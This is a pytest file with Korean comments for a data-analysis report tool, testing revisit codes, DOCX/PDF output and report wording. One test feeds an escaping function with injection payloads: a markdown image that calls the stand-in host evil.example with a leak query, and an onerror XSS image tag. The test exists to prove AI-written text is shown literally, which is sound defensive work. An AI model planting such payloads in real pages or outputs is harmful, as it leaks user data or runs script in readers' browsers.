"""보고서(render_report)·그림·재방문 코드."""

import re
from datetime import date

import pytest
from docx import Document

from oreum.analysis.effect import Event, estimate_effect, falsify
from oreum.analysis.status import compute_status
from oreum.data import refs
from oreum.data.synthetic import SynthConfig, default_event, make_panel, to_monthly
from oreum.report import figures
from oreum.report.render import ReportInput, render_report, source_label, template_texts
from oreum.report.revisit import ALPHABET, RevisitCodeError, RevisitPlan, decode, encode, format_code
from oreum.rules import default_rules
from oreum.schema.results import LevelPoint

R = default_rules()
AEWOL = refs.emd_code("애월읍")
PNG = b"\x89PNG\r\n\x1a\n"

PLAN = RevisitPlan(
    kind="single", dataset_id="hub:583", metric_id="pop_visit", targets=(refs.emd_code("대정읍"),),
    start=date(2024, 11, 28), length=4, rules_version=1, seed=20261120, rain=True,
)  # fmt: skip
CODE = encode(PLAN)


# ---------------------------------------------------------------- 재방문 코드


def test_재방문_코드는_16자이고_되돌리면_같은_계획():
    """형식 2 (2026-11-05): 손으로 옮겨 적기 쉽게 32자 → 16자 (지역 1~2곳)."""
    assert len(CODE) == 16 and set(CODE) <= set(ALPHABET)
    assert decode(CODE) == PLAN
    assert decode(format_code(CODE).lower()) == PLAN  # 구분자·소문자 허용
    assert format_code(CODE).count("-") == 3


def test_지역이_많거나_시드가_다르면_코드가_조금_길어진다():
    four = tuple(refs.emd_code(n) for n in ("구좌읍", "성산읍", "표선면", "남원읍"))
    multi = RevisitPlan(**{**PLAN.__dict__, "kind": "multi", "targets": four})
    assert len(encode(multi)) == 20 and decode(encode(multi)) == multi
    odd = RevisitPlan(**{**PLAN.__dict__, "seed": 7})
    assert decode(encode(odd)) == odd


def test_예전_32자_코드도_읽는다():
    from oreum.report.revisit import _encode_v1

    old = _encode_v1(PLAN)
    assert len(old) == 32 and decode(old) == PLAN


def test_시차_시행_코드도_되돌아온다():
    targets = tuple(refs.emd_code(n) for n in ("구좌읍", "성산읍", "표선면"))
    plan = RevisitPlan(
        kind="staggered", dataset_id="hub:583", metric_id="pop_visit", targets=targets,
        start=date(2024, 3, 1), length=30, rules_version=1, seed=7, stagger_days=(31, 61),
        direction="up", bundle="B", commercial=True,
    )  # fmt: skip
    assert decode(encode(plan)) == plan


def test_한_글자만_틀려도_알아챈다():
    for i in range(len(CODE)):
        for ch in ALPHABET:
            if ch != CODE[i]:
                with pytest.raises(RevisitCodeError):
                    decode(CODE[:i] + ch + CODE[i + 1 :])


@pytest.mark.parametrize(("text", "msg"), [("ABC", "16자"), ("U" * 16, "쓸 수 없는 글자")])
def test_잘못된_모양의_코드(text, msg):
    with pytest.raises(RevisitCodeError, match=msg):
        decode(text)


def test_코드에_넣을_수_없는_값은_거부():
    with pytest.raises(ValueError, match="비트 범위"):
        encode(RevisitPlan(**{**PLAN.__dict__, "length": 300}))


# ---------------------------------------------------------------- 보고서


@pytest.fixture(scope="module")
def monthly_status():
    m = to_monthly(make_panel(SynthConfig(), 0).panel)
    return compute_status(m, [AEWOL], date(2024, 1, 1), date(2024, 6, 30))


def _inp(status, **kw) -> ReportInput:
    base = dict(
        run_id="r_test", question="애월읍 외식업 매출 2026년 상반기 추이", grade="R",
        dataset_name="외식업 포스 이용 현황(읍면동)", data_start=date(2024, 1, 1), data_end=date(2024, 6, 30),
        revisit_code=CODE, synthetic=True, status=status,
    )  # fmt: skip
    return ReportInput(**{**base, **kw})


def test_보고서_질문_줄_아래에_실제로_분석한_대상을_적는다(monthly_status):
    """되묻기에서 주제가 바뀌면 질문과 다른 것을 분석함: 제목만 보고 오해하지 않게 (2026-11-16)."""
    from oreum.report.render import report_blocks

    target = "대정읍, 읍면동 단위 내국인 유동인구 방문인구, 사건 기간 2025-11-20 ~ 2025-11-23"
    inp = _inp(monthly_status, question="들불축제 때 사람 얼마나 왔어요", summary=target, kind="status")
    blocks = report_blocks(inp, ["글"], {}, [], "출처")
    # 질문이 제목이고, 바로 아래에 실제 대상 (2026-11-17: 제목이 늘 «오름 보고서»였음)
    assert blocks[0] == ("h1", "들불축제 때 사람 얼마나 왔어요 (가상 데이터)")
    assert blocks[1] == ("sub", f"실제로 분석한 대상: {target}")
    # 질문이 없는 계획(폼·재방문 코드)은 지역과 지표가 제목이고, 대상은 분석 개요 표의 대상 줄에만
    inp = _inp(monthly_status, question="(폼 입력)", summary=target, kind="status")
    plain = report_blocks(inp, [], {}, [], "")
    assert (
        plain[0][0] == "h1"
        and plain[0][1].startswith("대정읍 ")
        and plain[0][1].endswith("현황 (가상 데이터)")
    )
    assert not any(k in ("p", "sub") and "실제로 분석한 대상" in str(v) for k, v in plain)


def test_묶음_A는_지수_그림과_증감률_표_보고서를_쓴다(monthly_status, tmp_path):
    res = render_report(_inp(monthly_status), R, tmp_path)
    assert res.gate.passed and res.written
    names = sorted(p.relative_to(tmp_path / "r_test").as_posix() for p in res.files)
    assert names == [
        "export_reason.txt",
        "figures/fig_index.png",
        "report.docx",
        "report.pdf",
        "tables/tbl_yoy.png",
    ]
    assert (tmp_path / "r_test/figures/fig_index.png").read_bytes().startswith(PNG)
    text = "\n".join(p.text for p in Document(tmp_path / "r_test/report.docx").paragraphs)
    assert format_code(CODE) in text and "제주빅데이터센터" in text and "가상 데이터" in text
    assert "fig_level" not in (tmp_path / "r_test/export_reason.txt").read_text(encoding="utf-8")


def test_수준_그림을_더하면_막히고_파일을_하나도_쓰지_않는다(monthly_status, tmp_path):
    res = render_report(_inp(monthly_status, add_level_figure=True), R, tmp_path)
    assert not res.gate.passed and not res.written
    assert "G3_GROWTH_WITH_LEVEL" in res.gate.label
    assert not (tmp_path / "r_test").exists()


def test_묶음_B는_수준_그림만_내고_작은_칸을_범주화한다(monthly_status, tmp_path):
    small = monthly_status.model_copy(
        update={"level_series": [LevelPoint(date=p.date, value=p.value, count=5 if i == 0 else 50)
                                 for i, p in enumerate(monthly_status.level_series)]}
    )  # fmt: skip
    res = render_report(_inp(small, bundle="B"), R, tmp_path)
    assert res.gate.passed
    names = {p.name for p in res.files}
    assert "fig_level.png" in names and "fig_index.png" not in names and "tbl_yoy.png" not in names
    assert any("«10 미만»" in f for f in res.gate.auto_fixes)


def test_O등급은_반출_사유_문안이_없다(monthly_status, tmp_path):
    res = render_report(_inp(monthly_status, grade="O", synthetic=False), R, tmp_path)
    assert res.gate.passed and res.gate.label == "O등급: 반출 제한 없음"
    names = {p.name for p in res.files}
    assert "export_reason.txt" not in names and {"fig_index.png", "fig_level.png"} <= names
    assert source_label(_inp(monthly_status, grade="O"), R).startswith("제주데이터허브")


def test_효과_판정_문장에는_판정_단계와_숫자_종류가_붙는다():
    cfg = SynthConfig()
    e = default_event(cfg, size=0.4)
    sp = make_panel(SynthConfig(effects=(e,)), 0)
    ev = Event(e.targets, e.start, e.end)
    res = falsify(sp.panel, estimate_effect(sp.panel, ev, R), R, sp.rain)
    texts = template_texts(_inp(None, effect=res, grade="O"))
    text, nums = texts[0]
    assert text.startswith(("근거 강함", "근거 약함", "근거 없음"))
    assert {n.kind for n in nums} >= {"pct", "rank"}
    assert "p =" not in text  # 통계 용어는 «자세히»에만 (2026-11-05 점검)
    # 화면 타일과 같은 «N번 중 k번꼴» (예전 «견주어 1위»는 지역 순위로 읽혔음, 화면 점검 B10)
    assert f"{res.n_placebo + 1}번 중" in text and "위)" not in text
    assert not any(n.kind in {"level", "count"} for n in nums)


def test_수준_그림은_작은_칸을_그리지_않는다():
    pts = [LevelPoint(date=date(2024, m, 1), value=v, count=c) for m, v, c in [(1, 100, 50), (2, 9.4, None)]]
    png, drawn_min = figures.level_figure(pts, "t", "출처", min_cell=10, small_label="10 미만")
    assert png.startswith(PNG) and drawn_min == 50  # 9.4는 건수가 없어 값 자체로 판단 → 범주화


def test_칸이_많은_수준_그림은_달이_바뀌는_칸에만_눈금():
    """일 단위 270칸에 눈금을 다 달면 날짜가 겹쳐 뭉개짐 (2026-11-04 패키지 시험에서 발견)."""
    from datetime import timedelta

    import matplotlib.pyplot as plt

    from oreum.schema.results import LevelPoint

    pts = [LevelPoint(date=date(2024, 4, 6) + timedelta(days=i), value=80000.0) for i in range(270)]
    seen = {}
    real_close = plt.close

    def keep(fig=None):
        seen["ticks"] = len(fig.axes[0].get_xticks())
        real_close(fig)

    plt.close = keep
    try:
        png, _ = figures.level_figure(pts, "수준", "시험", min_cell=10, small_label="10 미만")
    finally:
        plt.close = real_close
    assert png[:4] == b"\x89PNG" and seen["ticks"] == 9  # 2024-04 ~ 2024-12


def test_보고서_docx는_모든_스타일에_한글_글꼴을_지정한다(tmp_path, monthly_status):
    """동아시아 글꼴이 비면 Word가 한글을 □로 그림 (2026-11-04 깨끗한 Windows에서 발견)."""
    import re
    import zipfile

    from oreum.report.render import DOCX_FONT, _docx

    data = _docx(_inp(monthly_status), ["근거 강함: 한글 문장"], {}, ["한계 한 줄"], "출처")
    path = tmp_path / "x.docx"
    path.write_bytes(data)
    xml = zipfile.ZipFile(path).read("word/styles.xml").decode("utf-8")
    for sid in ("Normal", "Heading1", "Heading2", "ListBullet"):
        style = re.search(rf'w:styleId="{sid}".*?</w:style>', xml, re.S).group(0)
        assert f'w:eastAsia="{DOCX_FONT}"' in style and "eastAsiaTheme" not in style, sid


def test_보고서에_분석_한_줄과_화면과_같은_한계가_들어간다(monthly_status, tmp_path):
    """예전엔 질문 칸에 «(폼 입력)»만 있고 화면의 한계 문구가 빠졌음 (2026-11-05 점검)."""
    from oreum.report import messages as msg
    from oreum.report.render import limits_for

    lim = [*limits_for("hub:583", "single"), "내장 데이터가 2023-12-19부터라 그 뒤 기간으로 분석했습니다"]
    res = render_report(
        _inp(monthly_status, question="(폼 입력)", summary="대정읍 …", limits=lim, kind="status"), R, tmp_path
    )
    doc = Document(tmp_path / "r_test/report.docx")
    text = "\n".join(p.text for p in doc.paragraphs)
    # 분석 한 줄은 «분석 개요» 표의 대상 줄에, 결과·주의는 «핵심 요약» 상자에 (2026-11-17 짜임을 다듬음)
    glance = _docx_glance(tmp_path / "r_test/report.docx")
    assert "(폼 입력)" not in text and glance[msg.GLANCE_TARGET] == "대정읍 …"
    # 현황도 화면처럼 방법 줄이 있음 (2026-11-16: 화면과 보고서의 줄이 달랐음)
    assert list(glance) == [
        msg.GLANCE_TARGET, msg.GLANCE_HOW, msg.REPORT_ROW_DATA, msg.REPORT_ROW_CODE,
        msg.GLANCE_RESULT, msg.GLANCE_CAUTION,
    ]  # fmt: skip
    assert glance[msg.GLANCE_HOW] == msg.KIND_TEXT_DOC["status"]
    assert glance[msg.GLANCE_CAUTION] == (  # 문서는 합니다체. 가상 데이터라는 말이 맨 앞
        f"{msg.GLANCE_SYNTHETIC_DOC} {msg.GLANCE_NO_CAUTION_DOC}{msg.GLANCE_LIMITS_BELOW_DOC}"
    )
    heads = [p.text for p in doc.paragraphs if p.style.name == "Heading 2"]
    # 현황은 화면처럼 «근거» 구획 없이 그림을 «결과» 안에 (2026-11-16: 화면 «02 한계», 보고서 «03 한계»였음)
    want = [msg.REPORT_SECTIONS[k] for k in ("overview", "result", "limits", "take")]
    assert heads == [msg.REPORT_SECTION.format(no=no, name=name) for no, name in enumerate(want, 1)]
    assert msg.LIMIT_POP_ESTIMATE in text and "2023-12-19부터라" in text
    assert res.gate.passed
    assert limits_for("center:1-19", "status") == []


def test_보고서에_설명을_쓴_AI와_판정에_AI를_쓰지_않았음을_적는다(monthly_status, tmp_path):
    """NFR-18 사용 AI 명시: AI가 설명을 썼으면 모델 이름, 아니면 «정해진 문장 틀»."""
    from oreum.llm.explain import Explanation
    from oreum.report import messages as msg
    from oreum.report.render import explain_source_text
    from oreum.schema.run import LlmCall

    render_report(_inp(monthly_status), R, tmp_path)
    text = "\n".join(p.text for p in Document(tmp_path / "r_test/report.docx").paragraphs)
    assert msg.EXPLAIN_BY_TEMPLATE in text and msg.JUDGE_NO_AI in text

    call = LlmCall(stage="explain", model="claude-haiku-5-5", prompt_version="explain.v1",
                   input_tokens=10, output_tokens=5)  # fmt: skip
    ex = Explanation(answer="가", detail="", limitations=[], numbers=[], source="llm", llm_calls=[call])
    assert explain_source_text(ex) == msg.EXPLAIN_BY_AI.format(model="Claude Haiku 5.5")
    assert explain_source_text(None) == msg.EXPLAIN_BY_TEMPLATE


@pytest.mark.parametrize(
    "attack",
    [
        "![x](http://evil.example/leak?q=1)",  # 이미지: 화면을 여는 순간 외부 주소로 요청
        "[여기를 누르세요](http://evil.example)",
        "<img src=x onerror=alert(1)>",
        "# 큰 제목으로 화면 덮기",
        "| 표 | 만들기 |\n|---|---|",
        "`코드`와 **굵게**, ~~취소선~~",
        "1. 목록\n- 목록",
    ],
)
def test_AI_문장은_마크다운으로_그려지지_않게_글자_그대로_낸다(attack):
    """설명 카드·되묻기 질문·선택지·Agent 기록에 쓰는 msg.plain (2026-11-06 LLM 출구 막기)."""
    import re

    from oreum.report import messages as msg

    out = msg.plain(attack)
    # 마크다운·HTML로 읽힐 기호는 모두 \ 뒤에 있음 → 글자로만 보임
    assert not re.search(r"(?<!\\)[`*_\[\]()#!|<>~]", out)
    assert re.sub(r"\\(.)", r"\1", out).replace("  \n", "\n") == attack  # 글자는 그대로


def test_AI_문장이_나가는_화면은_모두_plain을_거친다():
    from oreum.config import ROOT

    ask = (ROOT / "app" / "views" / "ask.py").read_text(encoding="utf-8")
    result = (ROOT / "app" / "views" / "result.py").read_text(encoding="utf-8")
    assert "msg.plain(loop.ask.question)" in ask and "msg.plain(opt)" in ask and "msg.plain(line)" in ask
    assert "msg.plain(ex.answer)" in result and "msg.plain(ex.detail)" in result


# ---------------------------------------------------------------- 보고서 PDF (2026-11-16)


def test_보고서는_docx와_같은_내용의_PDF로도_나온다(tmp_path, monthly_status):
    """센터 PC에 Word가 있는지 확인하지 못해, Word 없이 열리는 PDF를 함께 냄."""
    import re

    from oreum.report.pdf import report_pdf
    from oreum.report.render import report_blocks

    res = render_report(_inp(monthly_status), default_rules(), tmp_path)
    assert res.written
    names = sorted(p.name for p in res.files)
    assert "report.docx" in names and "report.pdf" in names
    pdf = (tmp_path / "r_test/report.pdf").read_bytes()
    assert pdf.startswith(b"%PDF-") and len(re.findall(rb"/Type /Page\b", pdf)) >= 1
    pngs = [p for p in res.files if p.suffix == ".png"]
    # 그림이 빠지지 않고, 다시 그리지 않고 원래 화소 그대로 (줄여 넣으면 글자가 뭉개짐).
    # 폭 360은 쪽마다 머리띠에 들어가는 로고 (센터 데이터 보고서에도 넣음, 2026-11-18)
    widths = re.findall(rb"/Width (\d+)", pdf)
    assert widths.count(b"960") == len(pngs) > 0 and set(widths) == {b"960", b"360"}
    assert b"/FontFile2" in pdf  # 글꼴을 파일에 심음: 한글 글꼴이 없는 PC에서도 깨지지 않음
    reason = (tmp_path / "r_test/export_reason.txt").read_text(encoding="utf-8")
    assert "report.pdf" in reason and "report.docx" in reason
    # 같은 블록이면 같은 파일 (만든 때 고정)
    blocks = report_blocks(_inp(monthly_status), ["글 한 줄"], {}, ["한계 한 줄"], "출처")
    assert report_pdf(blocks, "f") == report_pdf(blocks, "f")
    kinds = [k for k, _ in blocks]
    assert kinds[0] == "h1" and "h2" in kinds and "bullet" in kinds


def test_PDF는_긴_글을_줄_너비에_맞춰_끊고_쪽을_넘긴다():
    from oreum.report import pdf

    long = "가나다라마바사 " * 60 + "띄어쓰기없이아주길게이어지는말" * 12
    blocks = [("h1", "제목"), *[("p", long)] * 12, ("h2", "한계"), ("bullet", long)]
    pages = pdf._Pages(pdf._font())
    prop = pages._prop(10.5, False)
    lines = pages.wrap(long, prop, pdf.CONTENT_W)
    assert len(lines) > 5 and all(pages._width(s, prop) <= pdf.CONTENT_W for s in lines)
    assert "".join(lines).replace(" ", "") == long.replace(" ", "")  # 끊으면서 글자를 잃지 않음
    figs = pdf.layout(blocks, "바닥글")
    assert len(figs) > 1
    for fig in figs:  # 어느 글자도 위아래 여백 밖으로 나가지 않음
        ys = [t.get_position()[1] * pdf.PAGE_H for t in fig.texts]
        assert min(ys) >= 30 and max(ys) <= pdf.PAGE_H - pdf.MARGIN_TOP + 1
    assert figs[0].texts[-1].get_text() == f"- 1 / {len(figs)} -"


def test_그림은_글꼴_힌팅을_끄고_그린다():
    """맑은 고딕의 작은 글자용 보정이 matplotlib과 맞지 않아 «같»의 ㅏ 세로 획이 떨어져 보였음
    (2026-11-16 «전년 같은 달 대비»). 그림을 만드는 곳이 모두 같은 글자 설정(_style)을 거치는지도 봄."""
    import inspect

    import matplotlib.pyplot as plt

    plt.rcParams["text.hinting"] = "default"
    figures.growth_table([], "전년 같은 달 대비", "출처")
    assert plt.rcParams["text.hinting"] == "none"
    src = inspect.getsource(figures)
    makers = [f for f in src.split("\ndef ")[1:] if "plt.subplots(" in f]
    assert makers and all("_style()" in f for f in makers)  # 새 그림 함수가 설정을 빠뜨리지 않게


# ---------------------------------------------------------------- 한눈에 보기·구획 (2026-11-16)
# 화면과 보고서가 같은 함수로 같은 말을 냄

# 서술형 해요체 끝말. «~해 주세요» 같은 부탁은 보고서에도 쓰므로 넣지 않음
HAEYO = re.compile(r"(?:[어아여에예해돼워봐와줘져려라네]요|이요)(?![가-힣])")


def _docx_text(path) -> str:
    """보고서의 모든 글 (문단과 «한눈에 보기» 표)."""
    doc = Document(path)
    cells = [c.text for t in doc.tables for r in t.rows for c in r.cells]
    return "\n".join([*(p.text for p in doc.paragraphs), *cells])


def _docx_glance(path) -> dict[str, str]:
    """«분석 개요» 표의 줄(대상·방법 …)과 «핵심 요약» 상자의 결과·주의 줄."""
    from oreum.report import messages as msg

    doc = Document(path)
    rows = {r.cells[0].text: r.cells[1].text for r in doc.tables[0].rows}
    texts = [p.text for p in doc.paragraphs]
    at = texts.index(msg.REPORT_SUMMARY)
    for label, mark in ((msg.GLANCE_RESULT, "① "), (msg.GLANCE_CAUTION, "② ")):
        rows[label] = next(t for t in texts[at + 1 : at + 4] if t.startswith(mark))[len(mark) :]
    return rows


def _docx_heads(path) -> list[str]:
    return [p.text for p in Document(path).paragraphs if p.style.name == "Heading 2"]


def _screen():
    """화면(app/views/result.py)의 함수. 앱 폴더를 경로에 넣고 가져옵니다."""
    import sys

    from oreum.config import ROOT

    if str(ROOT / "app") not in sys.path:
        sys.path.insert(0, str(ROOT / "app"))
    from views import result

    return result


SINGLE = {
    "kind": "single", "metric_id": "pop_visit", "dataset_ids": ["hub:583"], "period": "D",
    "targets": [{"emd_nm": "대정읍", "start": "2024-11-28", "end": "2024-12-01"}],
    "period_range": None, "direction": "two", "commercial": False, "rain_use": True,
}  # fmt: skip
SEONGSAN = [{"emd_nm": "성산읍", "start": "2026-01-01", "end": "2026-06-30"}]
WHY = "패널이 사건 전 56칸과 사건 기간을 덮지 않습니다"  # 효과 계산이 실패했을 때의 까닭 (EffectInputError)


def _planned(form):
    from oreum.plan.check import plan_check
    from oreum.plan.form import draft_from_form

    d = draft_from_form(form, "시험 질문")
    return d, plan_check(d, R, today=date(2026, 11, 4), hub_coverage=(date(2019, 1, 1), date(2026, 7, 31)))


@pytest.fixture(scope="module")
def effect_run():
    from oreum.pipeline import analyze

    return analyze(*_planned(SINGLE), R, synthetic=True)


@pytest.fixture(scope="module")
def status_run():
    from oreum.pipeline import analyze

    return analyze(*_planned({**SINGLE, "kind": "status", "targets": SEONGSAN}), R, synthetic=True)


def test_효과를_못_냈으면_한눈에_보기의_방법_결과_주의_줄이_그_사실과_까닭을_말한다():
    """효과 계산이 실패해 화면에 빨간 «효과는 판정할 수 없어요»가 떠도, 한눈에 보기는 방법 «…(효과 판정)»,
    주의 «따로 걸린 것은 없어요»였음 (2026-11-16)."""
    from oreum.report import messages as msg
    from oreum.report.render import caution_line, glance_lines

    for doc in (False, True):
        line = caution_line(None, doc, kind="single", errors=[WHY])
        assert msg.GLANCE_CAUTION_FAILED.format(why=WHY) in line
        assert msg.GLANCE_NO_CAUTION not in line and msg.GLANCE_NO_CAUTION_DOC not in line
    rows = {k: (t, m) for k, t, m in glance_lines(target="대정읍 …", kind="single", errors=[WHY])}
    assert rows[msg.GLANCE_HOW][0] == msg.KIND_TEXT["single"] + "." + msg.GLANCE_HOW_FAILED
    assert rows[msg.GLANCE_RESULT][0] == msg.GLANCE_RESULT_FAILED_NONE
    assert rows[msg.GLANCE_CAUTION][1] is None  # 까닭은 구획이 아니라 빨간 상자에 있어 구획을 가리키지 않음
    # 현황은 그대로
    assert caution_line(None, kind="status") == msg.GLANCE_NO_CAUTION + msg.GLANCE_LIMITS_BELOW


def test_효과를_못_낸_결과의_보고서에도_그_사실과_까닭이_들어간다(effect_run, tmp_path):
    import dataclasses

    from oreum.pipeline import finish
    from oreum.report import messages as msg

    failed = dataclasses.replace(effect_run, effect=None, errors=[WHY], robust=[], compare_index=None)
    assert finish(failed, R, runs_dir=tmp_path, run_id="f")[0].written
    glance = _docx_glance(tmp_path / "f/report.docx")
    assert glance[msg.GLANCE_HOW].endswith(msg.GLANCE_HOW_FAILED_DOC)
    assert glance[msg.GLANCE_RESULT].startswith(msg.GLANCE_RESULT_FAILED_DOC.split("{")[0])
    assert msg.GLANCE_CAUTION_FAILED.format(why=WHY) in glance[msg.GLANCE_CAUTION]
    screen = {label: text for label, text, _ in _screen().glance_rows(failed)}
    assert screen[msg.GLANCE_HOW].endswith(msg.GLANCE_HOW_FAILED)
    assert msg.GLANCE_CAUTION_FAILED.format(why=WHY) in screen[msg.GLANCE_CAUTION]


def test_판단_불가면_주의_줄에_그_까닭이_나온다(effect_run):
    from oreum.report import messages as msg
    from oreum.report.render import REASON_KO, caution_line, cautions

    e = effect_run.effect.model_copy(
        update={"verdict": "undecidable", "undecidable_reasons": ["PRETREND_FAIL", "FEW_PLACEBO"],
                "downgrades": [], "limitations": ["가"]}
    )  # fmt: skip
    both = " / ".join(REASON_KO[r] for r in e.undecidable_reasons)
    assert cautions(e) == [msg.GLANCE_CAUTION_UNDECIDABLE.format(why=both), "가"]
    assert caution_line(e).startswith(msg.GLANCE_CAUTION_UNDECIDABLE.format(why=both))
    assert caution_line(e, doc=True).startswith(msg.GLANCE_CAUTION_UNDECIDABLE.format(why=both))


def test_가상_데이터면_주의_줄_맨_앞에_실제_값이_아니라는_말이_나온다(status_run, tmp_path):
    """화면에서는 안내 상자가 한눈에 보기 아래에 있고 주의 줄은 «따로 걸린 것은 없어요»였음 (2026-11-16)."""
    from oreum.pipeline import finish
    from oreum.report import messages as msg
    from oreum.report.render import caution_line

    assert caution_line(None, synthetic=True).startswith(msg.GLANCE_SYNTHETIC + " " + msg.GLANCE_NO_CAUTION)
    hit = type("E", (), {"downgrades": ["RAIN_SHRINK"], "limitations": []})()
    assert caution_line(hit, synthetic=True).startswith(msg.GLANCE_SYNTHETIC + " 비 온 날")
    assert msg.GLANCE_SYNTHETIC not in caution_line(None)
    assert finish(status_run, R, runs_dir=tmp_path, run_id="s")[0].written
    assert _docx_glance(tmp_path / "s/report.docx")[msg.GLANCE_CAUTION].startswith(msg.GLANCE_SYNTHETIC_DOC)
    screen = {label: text for label, text, _ in _screen().glance_rows(status_run)}
    assert screen[msg.GLANCE_CAUTION].startswith(msg.GLANCE_SYNTHETIC)


def test_구획_번호는_한_곳에서_정한다():
    from oreum.report.render import section_numbers

    assert section_numbers(True, True) == {"result": 1, "evidence": 2, "limits": 3, "take": 4}
    assert section_numbers(False, True) == {"result": 1, "limits": 2, "take": 3}  # 현황: «근거» 없음
    assert section_numbers(True, False) == {"result": 1, "evidence": 2, "take": 3}
    assert section_numbers(False, False) == {"result": 1, "take": 2}  # 한계가 없으면 «한계»도 없음


@pytest.mark.parametrize("run", ["effect_run", "status_run"])
def test_보고서의_구획_번호와_한눈에_보기는_화면과_같다(run, request, tmp_path):
    """화면은 현황이면 «01 결과 / 02 한계 / 03 보고서와 반출»인데 보고서는 그림이 있으면 «02 근거»를 넣어
    «03 한계»였고, 대상·방법·결과 줄도 서로 다른 문장이었음 (2026-11-16)."""
    from oreum.pipeline import finish
    from oreum.report import messages as msg

    a = request.getfixturevalue(run)
    assert finish(a, R, runs_dir=tmp_path, run_id="x")[0].written
    path = tmp_path / "x/report.docx"
    nos = _screen()._sections(a)
    # 문서는 «분석 개요»가 1번이라 화면보다 번호가 하나씩 크고, 이름은 문서답게 (2026-11-17).
    # 구획의 종류와 순서(결과 → 근거 → 한계 → 마지막)는 화면과 같음
    want = [msg.REPORT_SECTION.format(no=no + 1, name=msg.REPORT_SECTIONS[key]) for key, no in nos.items()]
    assert _docx_heads(path) == [msg.REPORT_SECTION.format(no=1, name=msg.REPORT_SECTIONS["overview"]), *want]
    screen = {label: text for label, text, _ in _screen().glance_rows(a)}
    paper = _docx_glance(path)
    labels = [msg.GLANCE_TARGET, msg.GLANCE_HOW, msg.GLANCE_RESULT, msg.GLANCE_CAUTION]
    assert list(screen) == labels and [k for k in paper if k in labels] == labels  # 문서에는 데이터·코드 줄도
    assert paper[msg.GLANCE_TARGET] == screen[msg.GLANCE_TARGET]  # 같은 꼴
    kind = a.plan.kind
    assert screen[msg.GLANCE_HOW].startswith(msg.KIND_TEXT[kind])
    assert paper[msg.GLANCE_HOW].startswith(msg.KIND_TEXT_DOC[kind])
    if a.effect is not None:
        assert screen[msg.GLANCE_HOW].endswith(msg.CHECK_LINE_ROUTE[a.effect.route])
        assert paper[msg.GLANCE_HOW].endswith(msg.CHECK_LINE_ROUTE_DOC[a.effect.route])
        assert paper[msg.GLANCE_RESULT].startswith(msg.VERDICT_SHORT[a.effect.verdict] + ": ")
    else:  # 숫자만 있는 줄은 글자까지 같음
        assert paper[msg.GLANCE_RESULT] == screen[msg.GLANCE_RESULT]
    assert not HAEYO.search(_docx_text(path)), HAEYO.findall(_docx_text(path))
    assert "니다" not in screen[msg.GLANCE_HOW]


def test_현황_보고서는_화면처럼_그림을_결과_안에_둔다(monthly_status):
    from oreum.report import messages as msg
    from oreum.report.render import report_blocks

    inp = _inp(monthly_status, kind="status")
    blocks = report_blocks(inp, ["글"], {"fig_index": PNG}, ["한계 한 줄"], "출처")
    marks = [(k, v) for k, v in blocks if k in ("h2", "img")]
    at = [k for k, _ in marks].index("img")
    assert marks[at - 1] == ("h2", msg.REPORT_SECTION.format(no=2, name=msg.REPORT_SECTIONS["result"]))
    heads = [v for k, v in blocks if k == "h2"]
    assert not any(msg.REPORT_SECTIONS["evidence"] in h for h in heads)
    assert heads[-2:] == [
        msg.REPORT_SECTION.format(no=3, name=msg.REPORT_SECTIONS["limits"]),
        msg.REPORT_SECTION.format(no=4, name=msg.REPORT_SECTIONS["take"]),
    ]
    # 그림 바로 아래에 번호 붙은 제목
    kinds = [k for k, _ in blocks]
    assert blocks[kinds.index("img") + 1] == (
        "cap",
        msg.REPORT_FIG.format(n=1, title=msg.FILE_KIND["fig_index"]),
    )


def test_한계가_없으면_한계_구획도_한계는_아래에_있다는_말도_없다(monthly_status):
    """notes 없는 센터 현황: 보고서에는 한계 구획이 없는데 주의 줄은 «데이터의 한계는 아래에 있습니다»였음."""
    from oreum.report import messages as msg
    from oreum.report.render import caution_line, report_blocks

    blocks = report_blocks(_inp(monthly_status, kind="status", synthetic=False), ["글"], {}, [], "출처")
    heads = [v for k, v in blocks if k == "h2"]
    assert heads[1:] == [
        msg.REPORT_SECTION.format(no=2, name=msg.REPORT_SECTIONS["result"]),
        msg.REPORT_SECTION.format(no=3, name=msg.REPORT_SECTIONS["take"]),
    ]
    title, summary = next(v for k, v in blocks if k == "box")
    assert title == msg.REPORT_SUMMARY and summary[-1] == msg.GLANCE_NO_CAUTION_DOC
    assert caution_line(None, limits=False) == msg.GLANCE_NO_CAUTION
    assert caution_line(None) == msg.GLANCE_NO_CAUTION + msg.GLANCE_LIMITS_BELOW


def test_보고서_한눈에_보기의_결과_줄은_AI_문장이_아니라_규칙_문장이다(effect_run, tmp_path):
    """AI 설명이 있으면 결과 줄이 AI가 쓴 문장이라 판정 이름이 빠질 수 있었고, «01 결과» 첫 문단과 똑같이
    두 번 나왔음 (2026-11-16). AI 문장은 «01 결과» 본문에만."""
    from oreum.llm.explain import Explanation
    from oreum.report import messages as msg
    from oreum.report.render import headline

    ai = Explanation(answer="AI가 쓴 한마디", detail="", limitations=[], numbers=[], source="llm")
    e = effect_run.effect.model_copy(update={"verdict": "weak", "downgrades": []})
    inp = _inp(effect_run.status, grade="O", effect=e, kind="single", explanation=ai, summary="대정읍 …")
    assert render_report(inp, R, tmp_path).written
    path = tmp_path / "r_test/report.docx"
    want = msg.GLANCE_VERDICT.format(verdict=msg.VERDICT_SHORT["weak"], text=headline(e, doc=True))
    assert _docx_glance(path)[msg.GLANCE_RESULT] == want and want.endswith("니다.")
    assert _docx_text(path).count("AI가 쓴 한마디") == 1


def test_결과_줄의_규칙_문장은_화면_결론_문장과_같다(effect_run):
    from oreum.report.render import headline

    for verdict in ("strong", "weak", "none"):
        e = effect_run.effect.model_copy(update={"verdict": verdict, "effect_pct": -3.2, "p": 0.5})
        assert headline(e) == _screen()._headline(e)
        assert headline(e, doc=True).endswith("니다.") and "적었" in headline(e, doc=True)
    gone = effect_run.effect.model_copy(
        update={"verdict": "undecidable", "undecidable_reasons": ["PRETREND_FAIL"]}
    )
    assert headline(gone) is None and _screen()._headline(gone) is None


def test_보고서_한계에는_화면용_해요체_문장이_들어가지_않는다(effect_run, tmp_path):
    """«…전년 대비 증감률은 내지 않았어요.»가 보고서 한계에 그대로 들어갔음 (2026-11-16)."""
    from oreum.pipeline import finish, limit_lines, no_yoy_reason

    assert effect_run.status.total_growth_pct is None
    screen, paper = no_yoy_reason(effect_run), no_yoy_reason(effect_run, doc=True)
    assert HAEYO.search(screen) and not HAEYO.search(paper) and paper.endswith("니다.")
    assert limit_lines(effect_run)[-1] == screen and limit_lines(effect_run, doc=True)[-1] == paper
